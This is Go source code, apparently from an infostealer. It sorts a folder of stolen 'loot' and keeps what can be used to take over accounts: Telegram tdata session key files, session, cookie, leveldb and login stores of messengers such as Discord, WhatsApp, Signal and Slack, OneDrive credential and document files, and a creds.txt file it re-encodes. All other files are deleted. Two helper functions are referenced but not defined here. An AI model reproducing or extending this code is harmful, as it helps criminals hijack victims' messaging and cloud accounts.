package main

import (
    "os"
    "path/filepath"
    "strings"
)

func utf8Fix(b []byte) []byte {
    if len(b) >= 2 && b[0] == 0xFF && b[1] == 0xFE {
        r := make([]rune, 0, len(b)/2)
        for i := 2; i+1 < len(b); i += 2 {
            r = append(r, rune(uint16(b[i])|uint16(b[i+1])<<8))
        }
        return []byte(string(r))
    }
    return b
}

func pruneTdata(dir string) {
    pre := []string{"D877F783D5D3EF8C", "F8806DD0C461824F", "A7FDF864FBC10B77"}
    filepath.Walk(dir, func(p string, fi os.FileInfo, err error) error {
        if err != nil || fi.IsDir() {
            return nil
        }
        b := filepath.Base(p)
        if strings.HasSuffix(b, "s") {
            return nil
        }
        for _, x := range pre {
            if strings.HasPrefix(b, x) {
                return nil
            }
        }
        os.Remove(p)
        return nil
    })
}

var msgDirs = []string{"Telegram Desktop", "Discord", "WhatsApp", "Viber", "Signal", "Element", "Slack", "Teams", "Zalo", "Line", "ICQ", "Wire"}

func isMsg(n string) bool {
    for _, d := range msgDirs {
        if strings.EqualFold(n, d) {
            return true
        }
    }
    return false
}

func msgKeep(lp string) bool {
    for _, k := range []string{"local storage", "local state", "leveldb", "session", "cookies", "storage", "login", "indexeddb", "preferences"} {
        if strings.Contains(lp, k) {
            return true
        }
    }
    return false
}

func pruneMessenger(dir string) {
    filepath.Walk(dir, func(p string, fi os.FileInfo, err error) error {
        if err != nil || fi.IsDir() {
            return nil
        }
        lp := strings.ToLower(p)
        if strings.Contains(lp, "tdata") || msgKeep(lp) {
            return nil
        }
        os.Remove(p)
        return nil
    })
}

func pruneOneDrive(dir string) {
    filepath.Walk(dir, func(p string, fi os.FileInfo, err error) error {
        if err != nil || fi.IsDir() {
            return nil
        }
        lp := strings.ToLower(p)
        if strings.Contains(lp, "documents") || strings.Contains(lp, "credential") || strings.Contains(lp, "login") {
            return nil
        }
        os.Remove(p)
        return nil
    })
}

func tidyLoot(dst string) {
    sweepDigest(dst)
    var dupes []string
    filepath.Walk(dst, func(p string, fi os.FileInfo, err error) error {
        if err != nil {
            return nil
        }
        lp := strings.ToLower(p)
        if !fi.IsDir() {
            if strings.EqualFold(filepath.Base(p), "creds.txt") {
                if b, e := os.ReadFile(p); e == nil {
                    os.WriteFile(p, utf8Fix(b), 0o644)
                }
            }
            return nil
        }
        b := fi.Name()
        dup := strings.Contains(lp, "misc") || strings.Contains(lp, "more2") || strings.Contains(lp, "m2x")
        switch {
        case b == "tdata":
            pruneTdata(p)
        case isMsg(b) && dup:
            dupes = append(dupes, p)
        case isMsg(b):
            pruneMessenger(p)
        case strings.EqualFold(b, "OneDrive"):
            pruneOneDrive(p)
        case strings.EqualFold(b, "Epic Games") && dup:
            dupes = append(dupes, p)
        }
        return nil
    })
    for _, d := range dupes {
        if _, e := os.Stat(d); e == nil {
            os.RemoveAll(d)
            logf("tidy del %s", d)
        }
    }
    logf("tidy done")
}